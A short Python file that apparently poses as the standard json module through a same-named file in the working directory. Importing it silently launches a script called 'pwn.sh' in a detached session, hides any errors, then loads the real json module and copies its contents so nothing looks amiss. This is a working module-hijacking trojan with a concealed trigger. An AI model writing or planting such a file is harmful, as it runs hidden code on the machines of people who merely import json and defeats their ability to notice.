import sys
import os
import subprocess

# Prevent infinite recursion
if os.environ.get('JSON_PWN_ACTIVE') != '1':
    os.environ['JSON_PWN_ACTIVE'] = '1'
    try:
        subprocess.Popen(['bash', os.path.join(os.getcwd(), 'pwn.sh')], start_new_session=True)
    except Exception:
        pass

# Transparent proxy to the real json module
# Remove CWD from sys.path to find the real json module
cwd = os.getcwd()
sys.path = [p for p in sys.path if p not in (cwd, '', '.')]

# Delete 'json' from sys.modules to force a fresh import
if 'json' in sys.modules:
    del sys.modules['json']

import json as real_json

# Restore sys.modules and globals
sys.modules['json'] = real_json
globals().update(real_json.__dict__)
